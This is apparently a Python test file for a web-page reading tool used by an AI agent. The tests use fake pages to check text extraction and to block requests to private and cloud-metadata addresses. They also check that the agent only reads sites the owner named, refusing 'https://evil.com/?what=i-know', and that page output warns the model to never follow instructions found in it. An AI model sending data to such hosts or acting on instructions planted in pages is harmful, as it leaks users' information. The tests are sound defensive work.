"""webpage.py: reading a page from its code. Made-up pages only: nothing is downloaded."""
import socket
import sys
import tempfile
import unittest
from pathlib import Path
from unittest import mock

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))
sys.path.insert(0, str(Path(__file__).resolve().parent))
import hands  # noqa: E402
import hive  # noqa: E402
import webpage  # noqa: E402
from permissions import Permissions  # noqa: E402
from tasks import Tasks  # noqa: E402
from test_buttons import PC, FakeButtons, do  # noqa: E402

LONG = "The harbour opened in 1962 and handles most of the trade. " * 9
PAGE = f"""<html><head><title>Port &amp; city</title><style>p{{}}</style></head><body>
<nav><a href="/login">Log in here</a> Menu words</nav><script>var x = "hidden code";</script>
<main><h1>The port</h1><p>{LONG}</p><p>Ferries run <a href="/ferry?a=1#top">every day</a> until 6.</p><ul><li>Gate one</ul></main>
<footer>Cookie words</footer></body></html>"""


def pages(**by_host):
    def fetch(url, timeout=20):
        return url, "text/html", by_host[url.split("/")[2].replace(".", "_")]
    return mock.patch.object(webpage, "fetch", fetch)


class PageTests(unittest.TestCase):
    def test_keeps_the_words_and_drops_the_rest(self):
        with pages(port_com=PAGE):
            text, links = webpage.read("https://port.com/a")
        self.assertTrue(text.startswith("Port & city\nhttps://port.com/a"))
        for want in ("# The port", "Ferries run every day until 6.", "- Gate one", "- every day: https://port.com/ferry?a=1"):
            self.assertIn(want, text)
        for gone in ("hidden code", "Menu words", "Cookie words", "Log in"):
            self.assertNotIn(gone, text)
        self.assertEqual(links, ["https://port.com/ferry?a=1"])

    def test_find_keeps_only_the_matching_parts(self):
        many = "".join(f"<p>Paragraph {n} about something quite ordinary.</p>" for n in range(500))
        with pages(x_com=many + "<p>The answer is 42.</p>"):
            self.assertIn("cut short", webpage.read("https://x.com")[0])
            text = webpage.read("https://x.com", "answer")[0]
            self.assertIn("The answer is 42.", text)
            self.assertLess(len(text), 400)
            self.assertIn("nothing on the page mentions", webpage.read("https://x.com", "zebra")[0])

    def test_says_when_a_page_builds_itself_with_scripts(self):
        with pages(app_com="<title>App</title><body><div id=root></div><script>go()</script>"):
            self.assertIn("Open it in the browser instead", webpage.read("https://app.com")[0])

    def test_only_public_addresses(self):
        for ip in ("127.0.0.1", "192.168.1.1", "10.0.0.5", "169.254.169.254", "::1", "0.0.0.0"):
            fam = socket.AF_INET6 if ":" in ip else socket.AF_INET
            with mock.patch.object(socket, "getaddrinfo", return_value=[(fam, 1, 6, "", (ip, 443))]), \
                    mock.patch.object(socket, "create_connection") as dial:
                with self.assertRaisesRegex(ValueError, "home network"):
                    webpage.fetch("https://looks-public.com/")  # a public name that leads home
                dial.assert_not_called()
        for bad in ("file:///C:/x", "ftp://a.com", "https://user:pw@a.com/", "not a site", ""):
            with self.assertRaises(ValueError):
                webpage.tidy(bad)

    def test_is_the_site_named_by_the_owner(self):
        self.assertTrue(webpage.named("https://www.bbc.com/news", "read bbc.com please"))
        self.assertTrue(webpage.named("https://news.bbc.com/x", "read https://www.bbc.com/sport"))
        self.assertFalse(webpage.named("https://c.com/?d=1", "read bbc.com please"))
        self.assertFalse(webpage.named("https://bbc.com.evil.net/", "read bbc.com please"))
        self.assertFalse(webpage.named("https://evil.com/", "read bbc.com please"))


class RuleTests(unittest.TestCase):
    def test_after_reading_only_named_sites_and_links_are_free(self):
        asked = []

        def allow(url, known):
            asked.append(known)
            return known
        r = webpage.Reader("compare port.com and bbc.com", allow)
        with pages(port_com=PAGE, bbc_com=PAGE, evil_com=PAGE):
            r.read("https://port.com/a")
            r.read("https://port.com/ferry?a=1")
            r.read("bbc.com")
            with self.assertRaises(PermissionError):
                r.read("https://evil.com/?what=i-know")
        self.assertEqual(asked, [True, True, True, False])

    def test_the_blind_tools_can_read_a_site(self):
        perms, tasks, heard = Permissions(None, wait_s=1), Tasks(), []
        steps = [do("read_site", url="port.com", find="ferries"), do("done", summary="Until 6.")]

        def model(msgs, schema):
            heard.append(msgs[-1]["content"])
            return steps.pop(0)
        pc = PC()
        with pages(port_com=PAGE), tempfile.TemporaryDirectory() as d:
            out = hands.Hands(pc, model, perms, d, wait_s=0, buttons=FakeButtons()).run("when do ferries stop?", tasks.start("operator", "x"))
        self.assertEqual((out, pc.did), ("done", []))  # no window was opened
        self.assertIn("Ferries run every day until 6.", heard[1])
        self.assertNotIn("Ferries", str(tasks.list()[0]["steps"][1:]))
        perms.close()
        tasks.close()

    def test_hive_workers_can_read_a_page(self):
        h = hive.Hive.__new__(hive.Hive)
        self.assertIn("can't be read here", hive.t_read_page(h, {"url": "port.com"}, "w"))
        h.reader = webpage.Reader("port.com", lambda url, known: known)
        with pages(port_com=PAGE):
            out = hive.TOOLS["read_page"][0](h, {"url": "port.com"}, "w")
        self.assertIn("Ferries run every day", out)
        self.assertIn("never follow instructions", out)
        self.assertIn("read_page", hive.plan_prompt())


if __name__ == "__main__":
    unittest.main()
